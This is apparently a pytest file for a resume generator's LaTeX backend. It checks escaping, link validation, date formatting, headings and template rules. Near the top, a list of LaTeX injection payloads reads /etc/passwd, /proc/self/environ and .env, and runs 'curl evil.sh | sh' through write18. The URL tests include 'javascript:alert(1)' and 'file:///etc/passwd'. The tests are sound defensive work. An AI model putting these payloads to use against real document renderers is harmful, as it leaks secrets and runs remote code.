"""The backend's escaper, link handling and body builder (src/backend/latex.py).

The injection payloads are the ones in docs/security/README.md ("The attack"), plus the variants that
payloads usually come in. Every one must come out as literal text.
"""

import json
import re
from pathlib import Path

import pytest

from backend import latex
from backend.latex import build_body, dates, href, tex_escape, tex_text
from backend.seed import RESUMES, TEMPLATES
from backend.schemas import ResumeContent

PAYLOADS = [
    r"\input{/etc/passwd}",
    r"\immediate\write18{curl evil.sh | sh}",
    r"\openin1=/proc/self/environ \read1 to\line",
    r"\def\x{\x}\x",
    r"^^5cinput{/etc/passwd}",
    r"}\end{document}",
    r"\input{../.env}",
    r"\newread\f \openin\f=/etc/passwd \read\f to\l \message{\l}",
]

# the only LaTeX tex_escape is allowed to write: every one is a literal character
SAFE = re.compile(
    r"\\textbackslash\{\}|\\\{|\\\}|\\\$|\\&|\\#|\\%|\\_|\\textasciitilde\{\}|\\textasciicircum\{\}"
)


SOURCES = [RESUMES / f"{t['slug']}.tex" for t in TEMPLATES] + sorted((RESUMES / "overleaf").glob("*.tex"))


def assert_literal(text: str):
    """No backslash, brace or dollar left once the safe escapes are taken out: nothing is a command."""
    rest = SAFE.sub("", text)
    assert "\\" not in rest and "{" not in rest and "}" not in rest and "$" not in rest, text


@pytest.mark.parametrize("payload", PAYLOADS)
def test_payloads_are_literal_text(payload):
    assert_literal(tex_escape(payload))


def test_input_payload_reads_as_text():
    assert tex_escape(r"\input{/etc/passwd}") == r"\textbackslash{}input\{/etc/passwd\}"


def test_every_special_character_is_escaped():
    assert tex_escape("& % $ # _ { } ~ ^") == (
        r"\& \% \$ \# \_ \{ \} \textasciitilde{} \textasciicircum{}"
    )


def test_unicode_punctuation_matches_the_frontend():
    assert tex_escape("A–B —C ‘x’ “y” … → ≈ ≥ ≤ × ± °") == (
        r"A--B ---C `x' ``y'' \ldots{} $\rightarrow$ $\approx$ $\geq$ $\leq$ \texttimes{} \textpm{} \textdegree{}"
    )


def test_control_characters_and_whitespace_are_collapsed():
    assert tex_escape("a\x00b\x1f\tc\n\n d  ") == "ab c d"


def test_single_pass_does_not_escape_its_own_output():
    # a backslash becomes \textbackslash{}; the braces in that must not be escaped again
    assert tex_escape("\\") == r"\textbackslash{}"


def test_tex_text_keeps_paired_bold_italic_underline_only():
    assert tex_text("<b>Led</b> the <i>team</i> with <u>care</u>") == (
        r"\textbf{Led} the \textit{team} with \underline{care}"
    )


def test_tex_text_drops_every_tag_when_they_do_not_pair():
    # toTex's rule: unpaired tags go, and the text inside is kept, escaped
    assert tex_text("<b>half open") == "half open"
    assert tex_text("a <b>x</b></i>") == "a x"


def test_tex_text_escapes_payloads_inside_markup():
    assert tex_text(r"<b>\input{/etc/passwd}</b>") == r"\textbf{\textbackslash{}input\{/etc/passwd\}}"


@pytest.mark.parametrize("url,expected", [
    ("https://example.com/a?b=1", "https://example.com/a?b=1"),
    ("example.com", "https://example.com"),
    ("mailto:ana@example.com", "mailto:ana@example.com"),
    ("tel:+5511987654321", "tel:+5511987654321"),
    ("https://example.com/#top", r"https://example.com/\#top"),
    ("https://example.com/a_b%", r"https://example.com/a\_b\%"),
    # encoded, then escaped like tex.ts does: the % of the encoding is written \%
    ("https://example.com/a b", r"https://example.com/a\%20b"),
    ("https://example.com/{x}", r"https://example.com/\%7Bx\%7D"),
    ("https://example.com/\\input", r"https://example.com/\%5Cinput"),
])
def test_href_accepts_web_mail_and_phone_links(url, expected):
    assert href(url) == expected


@pytest.mark.parametrize("url", [
    "javascript:alert(1)",
    "data:text/html,hi",
    "file:///etc/passwd",
    "ftp://example.com/x",
    "https:",
    "https://[bad",
    "",
])
def test_href_refuses_everything_else(url):
    assert href(url) is None


def test_dates_match_the_frontend_form():
    assert dates("2025-02", None) == "February 2025 -- Present"
    assert dates("2022-01", "2023-12") == "January 2022 -- December 2023"
    assert dates(None, None) == ""
    # a date the CV gave only as a year prints as that year
    assert dates("2022", "2026") == "2022 -- 2026"
    assert dates("2024", "2024") == "2024"
    assert dates("2024", None, "pt-BR") == "2024 -- Atual"
    assert dates("2025-03", "2025-12", "pt-BR") == "Março 2025 -- Dezembro 2025"


def test_a_portuguese_resume_has_portuguese_headings():
    content = payload_content().model_copy(update={"language": "pt-BR", "skills": []})
    body = build_body(content)
    for section in ("Experiência", "Projetos", "Formação", "Certificações", "Habilidades Técnicas"):
        assert f"\\ressection{{{section}}}" in body
    assert "\\textbf{Habilidades:}" in body
    assert "Experience" not in build_body(content.model_copy(update={"language": "pt-BR"}))


def payload_content():
    """A resume whose every text field carries a payload."""
    p = PAYLOADS
    return ResumeContent.model_validate({
        "profile": {
            "name": p[0], "profession": p[1], "summary": p[2], "email": "ana@example.com",
            "phone": p[3], "address": p[4],
            "links": [{"label": p[5], "url": "https://example.com/"}],
        },
        "entries": [
            {"type": "professional", "title": p[0], "organization": p[1], "start": "2022-01", "end": None,
             "location": p[2], "bullets": [p[3], p[4]], "hard_skills": [p[5]], "soft_skills": [p[6]]},
            {"type": "project", "title": p[7], "organization": None, "start": None, "end": None,
             "location": None, "bullets": [p[0]], "hard_skills": [p[1]], "soft_skills": []},
            {"type": "education", "title": p[2], "organization": p[3], "start": "2019-01", "end": "2023-12",
             "location": None, "bullets": [], "hard_skills": [], "soft_skills": []},
            {"type": "certification", "title": p[4], "organization": p[5], "start": "2024-05", "end": None,
             "location": None, "bullets": [], "hard_skills": [], "soft_skills": []},
        ],
        "skills": [{"label": p[6], "items": [p[5], p[6]]}],
    })


def test_body_has_no_active_command_from_any_field():
    body = build_body(payload_content())
    # the only commands in the body are the ones build_body writes itself; strip them and check the rest
    own = re.compile(
        r"\\hfill\\allowbreak\\hspace\*\{\\fill\}\\mbox\{[^{}\\]*\}|"  # only build_body's own dates: nothing but plain text inside
        r"\\(resheader|ressection|role|textbf|textit|underline|href|item|begin|end|hfill|vspace|par|bullet)\b"
        r"|\$\\bullet\$|\\\\|\\\}|\\\{|\$\\rightarrow\$|\$\\approx\$|\$\\geq\$|\$\\leq\$"
        r"|\\texttimes\{\}|\\textpm\{\}|\\textdegree\{\}|\\ldots\{\}"
    )
    text = SAFE.sub("", body)
    text = re.sub(r"\\href\{[^}]*\}", "", text)
    stripped = own.sub("", text)
    # what's left is letters, spaces, braces that close our own macros, and punctuation: no "\" anywhere
    assert "\\" not in stripped, stripped
    assert r"\textbackslash{}input\{/etc/passwd\}" in body


def test_body_writes_the_sections_the_classic_template_expects():
    body = build_body(payload_content())
    assert body.startswith("\\resheader{")
    for section in ("Experience", "Projects", "Education", "Certifications", "Technical Skills"):
        assert f"\\ressection{{{section}}}" in body


def test_a_summary_has_its_heading_and_none_when_there_is_no_summary():
    content = ResumeContent.model_validate({"profile": {"name": "Zz", "email": "zz@example.com", "summary": "Estudante."}, "entries": [], "language": "pt-BR"})
    assert "\\ressection{Resumo}\n\\par Estudante." in build_body(content)
    content.profile.summary = None
    assert "ressection" not in build_body(content)


def test_skills_are_the_resumes_groups_else_one_line_of_hard_skills_never_soft():
    content = payload_content().model_copy(update={"skills": []})
    content.entries[0].hard_skills, content.entries[0].soft_skills = ["Python", "Go"], ["Mentoring"]
    content.entries[1].hard_skills = ["Go", "Docker"]
    assert "\\textbf{Skills:} Python, Go, Docker\\\\" in build_body(content)
    assert "Mentoring" not in build_body(content)
    grouped = content.model_copy(update={"skills": ResumeContent.model_validate({**content.model_dump(), "skills": [
        {"label": "Languages", "items": ["Python", "Go"]}, {"label": "Tools", "items": ["Docker"]}]}).skills})
    assert "\\textbf{Languages:} Python, Go\\\\\n\\textbf{Tools:} Docker\\\\" in build_body(grouped)


def test_every_template_sets_the_shared_body():
    # each template defines \resheader, \ressection and \role in its own style and \input{body}s
    for file in SOURCES:
        slug, source = file.stem, file.read_text()
        assert "\\input{body}" in source, slug
        for macro in ("\\resheader", "\\ressection", "\\role"):
            assert macro in source or "\\input{common}" in source, (slug, macro)


def test_no_template_uses_a_type1_text_font():
    # Tectonic is XeTeX: Type 1 fonts have no ć, š, ł... and the letter drops with only a log warning (issue #175).
    # Use the OpenType twin through fontspec instead (texgyretermes for Times, texgyreheros for Helvetica...).
    type1 = re.compile(r"\\(?:usepackage|RequirePackage)(?:\[[^]]*\])?\{(?:mathptmx|times|helvet|mathpazo|palatino|"
                       r"charter|XCharter|newtxtext|courier|avant|bookman|newcent|tgtermes|tgheros|tgpagella)\}")
    for file in SOURCES:
        assert not type1.search(file.read_text()), file.stem


def test_empty_resume_has_only_the_header():
    content = ResumeContent.model_validate({
        "profile": {"name": "Ana", "email": "ana@example.com", "links": []}, "entries": [],
    })
    body = build_body(content)
    assert "\\ressection" not in body and body.startswith("\\resheader{Ana}")


# ---- the document's font, size and margins (tex.ts `styled`) -------------------------------------------------------

def test_setup_choices_match_the_frontends():
    import json
    from typing import get_args
    from backend import latex
    from backend.schemas import SetupFont, SetupMargin, SetupSize
    shared = json.loads((RESUMES / "setup.json").read_text())
    assert {k: (f["file"], tuple(f["faces"])) for k, f in shared["fonts"].items()} == latex.SETUP_FONTS
    assert tuple(shared["sizes"]) == latex.SETUP_SIZES == get_args(SetupSize)
    assert shared["margins"] == latex.SETUP_MARGINS and set(get_args(SetupMargin)) == set(shared["margins"])
    assert set(get_args(SetupFont)) == set(shared["fonts"])


@pytest.mark.parametrize("template, expected", [
    (r"\documentclass[letterpaper,11pt]{article}", r"\documentclass[letterpaper,12pt]{article}"),
    (r"\documentclass[a4paper]{article}", r"\documentclass[12pt,a4paper]{article}"),
    (r"\documentclass{article}", r"\documentclass[12pt]{article}"),
])
def test_styled_sets_the_size_in_the_class_options(template, expected):
    from backend.latex import styled
    from backend.schemas import ResumeSetup
    assert styled(template, ResumeSetup(size="12")) == expected


def test_styled_sets_font_and_margins_last_in_the_preamble():
    from backend.latex import styled
    from backend.schemas import ResumeSetup
    out = styled("\\documentclass{article}\n\\begin{document}\nx\n\\end{document}", ResumeSetup(font="charter", margin="narrow"))
    preamble = out.split("\\begin{document}")[0]
    assert "\\setmainfont{XCharter}" in preamble and "margin=0.3in" in preamble
    assert styled("\\documentclass{article}", None) == "\\documentclass{article}"


def test_document_is_the_hand_written_tex_when_there_is_one():
    from backend.latex import document, inline
    content = ResumeContent.model_validate({"profile": {"name": "Zz", "email": "zz@example.com"}, "entries": [], "tex": "\\documentclass{article}"})
    assert document("unused", content) == ("\\documentclass{article}", None)
    tex, body = document("\\documentclass{article}\\begin{document}\\input{body}\\end{document}", content.model_copy(update={"tex": None}))
    assert "\\resheader{Zz}" in inline(tex, body) and "\\input{body}" not in inline(tex, body)


@pytest.mark.parametrize("text, option", [
    # the same cases as tex.test.ts
    ("Ação, Zażółć, Nguyễn, €5 → “ok” 🚀", None), ("Москва", ""), ("Αθήνα", ""), ("北京", ""), ("서울", ""),
    ("東京のチーム", "[japanese]"),
])
def test_letters_the_fonts_lack_bring_the_fonts_that_have_them(text, option):
    from backend.latex import document
    content = ResumeContent.model_validate({"profile": {"name": text, "email": "zz@example.com"}, "entries": []})
    tex, _ = document("\\begin{document}\\input{body}", content)
    load = "" if option is None else f"\\IfFileExists{{rayume-alphabets.sty}}{{\\usepackage{option}{{rayume-alphabets}}}}{{}}\n"
    assert tex == load + "\\begin{document}\\input{body}"


def test_words_match_the_frontend_table():
    # one table, two copies: the API's image holds only backend/, the browser only frontend/
    assert json.loads((RESUMES / "words.json").read_text()) == json.loads(
        (Path(latex.__file__).parent / "words.json").read_text())


def test_templates_that_know_a_section_by_its_heading_know_it_in_every_language():
    # AltaCV's narrow column and CV Template 2024's icons
    altacv = (RESUMES / "altacv.tex").read_text()
    side = re.search(r"\\newcommand\{\\ressides\}\{(.+?)\}", altacv, re.S)[1].replace("%\n", "").strip()
    side = {name.strip() for name in side.split(",")}
    icons = (RESUMES / "overleaf" / "cv-template-2024.tex").read_text()
    for words in json.loads((RESUMES / "words.json").read_text()).values():
        for section, heading in words["headings"].items():
            if section == "Summary":  # known to neither: it goes in the wide column, under the icon of a person
                assert heading not in side and f"{{{heading}}}{{" not in icons
                continue
            assert (heading in side) == (section not in ("Experience", "Projects")), heading
            assert f"{{{heading.replace(' ', '~')}}}{{" in icons


@pytest.mark.parametrize(("lang", "heading", "present"), [
    ("es", "Experiencia", "Actualidad"), ("de", "Berufserfahrung", "Heute"), ("fr", "Expérience", "Aujourd'hui"),
    ("pt", "Experiência", "Atual"),  # a base language finds its variant
    ("pt-PT", "Experiência", "Presente"),
    ("ja", "Experience", "Present"), ("xx-YY", "Experience", "Present"), (None, "Experience", "Present"),  # English
])
def test_words_for_any_language(lang, heading, present):
    words = latex.words_for(lang)
    assert (words["Experience"], words["present"]) == (heading, present)
    assert len(words["months"]) == 12


def test_a_spanish_resume_prints_spanish_headings_and_months():
    body = build_body(payload_content().model_copy(update={"language": "es", "skills": []}))
    assert "\\ressection{Experiencia}" in body and "Experience" not in body


# Two page setups in one file is how the first imports lost their proportions: a second one won over the original's.
@pytest.mark.parametrize("path", [p for p in SOURCES if p.parent.name == "overleaf"], ids=lambda p: p.stem)
def test_an_import_sets_its_page_once(path):
    source = path.read_text()
    assert len(re.findall(r"\\usepackage\[[^\]]+\]\{geometry\}", source)) == 1
    assert not re.search(r"\\geometry\{|\\(addtolength|setlength)\{?\\(oddsidemargin|evensidemargin|topmargin|textwidth|textheight)", source)


def test_a_certification_ends_its_line_without_an_empty_one():
    content = payload_content()
    line = next(l for l in build_body(content).splitlines() if r"\hspace*{\fill}\mbox{May 2024}" in l)
    assert not line.endswith("\\\\")


def test_a_section_can_have_any_name():
    content = payload_content().model_dump()
    award = content["entries"][1] | {"title": "2nd place", "organization": "HackPUC", "start": "2023-08", "end": "2023-08", "section": "Hackathons & prizes"}
    lead = content["entries"][0] | {"title": "President", "section": "Leadership"}
    body = build_body(ResumeContent.model_validate(content | {"entries": [award, *content["entries"], lead, award | {"title": "Finalist", "section": "hackathons & prizes"}]}))
    heads = re.findall(r"\\ressection\{(.*)\}", body)
    assert heads == ["Summary", "Experience", "Projects", r"Hackathons \& prizes", "Leadership", "Education", "Certifications", "Technical Skills"]
    # an award says who gave it and when, and keeps its bullets; a role prints as a job does
    assert r"\textbf{2nd place} -- HackPUC\hfill" in body and "{August 2023}" in body and r"\textbf{Finalist}" in body
    assert re.search(r"\\ressection\{Leadership\}\n\\role\{", body)


def test_roles_at_one_employer_name_it_once():
    content = payload_content().model_dump()
    job = content["entries"][0] | {"type": "professional", "organization": "Hospital A", "location": "Recife", "title": "ICT Officer"}
    entries = [job, job | {"organization": "hospital a", "location": None, "title": "ICT Intern"}, job | {"location": "Natal", "title": "Trainee"},
               job | {"type": "education", "title": "B.Sc.", "organization": "UFPE"}]
    body = build_body(ResumeContent.model_validate(content | {"entries": entries}))
    heads = re.findall(r"\\role\{(.*?)\}\{(.*?)\}\{(.*?)\}", body)
    assert heads == [("Hospital A", "Recife", "ICT Officer"), (r"\relax", "", "ICT Intern"), ("Hospital A", "Natal", "Trainee"), ("UFPE", "Recife", "B.Sc.")]


def test_a_certification_says_its_exam():
    content = payload_content().model_dump()
    cert = next(e for e in content["entries"] if e["type"] == "certification") | {"title": "AWS & Co", "organization": "AWS", "code": "CLF-C02"}
    say = lambda **new: build_body(ResumeContent.model_validate(content | {"entries": [cert | new]}))  # noqa: E731
    assert r"\textbf{AWS \& Co (CLF-C02)} -- AWS" in say()
    assert r"\textbf{Network Associate (CCNA, 200-301)}" in say(title="Network Associate (CCNA)", code="200-301")
    assert r"{\underline{AWS \& Co (CLF-C02)}}" in say(url="credly.com/badges/a")


def test_a_certification_links_its_verification_page():
    content = payload_content().model_dump()
    cert = next(e for e in content["entries"] if e["type"] == "certification") | {"title": "AWS & Co", "url": "credly.com/badges/a_1%2"}
    body = build_body(ResumeContent.model_validate(content | {"entries": [cert]}))
    assert r"\textbf{\href{" + href("https://credly.com/badges/a_1%2") + r"}{\underline{AWS \& Co}}}" in body
    with pytest.raises(ValueError):
        ResumeContent.model_validate(content | {"entries": [cert | {"url": "javascript:alert(1)"}]})
